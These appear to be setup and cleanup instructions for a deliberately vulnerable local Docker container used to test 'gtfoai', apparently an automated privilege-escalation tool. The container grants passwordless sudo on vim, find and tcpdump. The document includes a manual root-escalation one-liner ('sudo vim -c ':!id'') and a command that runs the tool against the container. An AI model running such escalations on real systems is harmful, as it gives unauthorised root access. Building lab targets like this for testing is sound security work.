```sh
# 1. Build and start
cd test-vict
./setup.sh

# 2. Connect via SSH
ssh -i ~/.ssh/test-vict/id_ed25519 -p 12222 alice@localhost

# 3. Inside container, verify setup:
alice@container:~$ sudo -l
# Should show NOPASSWD access to vim, find, tcpdump

alice@container:~$ which vim find tcpdump
# Should show paths like /usr/bin/vim

# 4. Test a manual exploit (for verification):
alice@container:~$ sudo vim -c ':!id' -c ':quit'
# Should output uid=0(root)

# 5. Exit and test gtfoai against the container:
exit
cd ..
go run ./cmd/gtfoai -host=localhost -port=12222 -user=alice \
    -key=~/.ssh/test-vict/id_ed25519 -print -debug
```

cleanup

```sh
# Stop container
docker compose down

# Remove container + image
docker compose down --rmi all -v

# Remove test SSH keys
rm -rf ~/.ssh/test-vict

# Remove known_hosts entry for localhost:12222
ssh-keygen -R "[localhost]:12222"
```
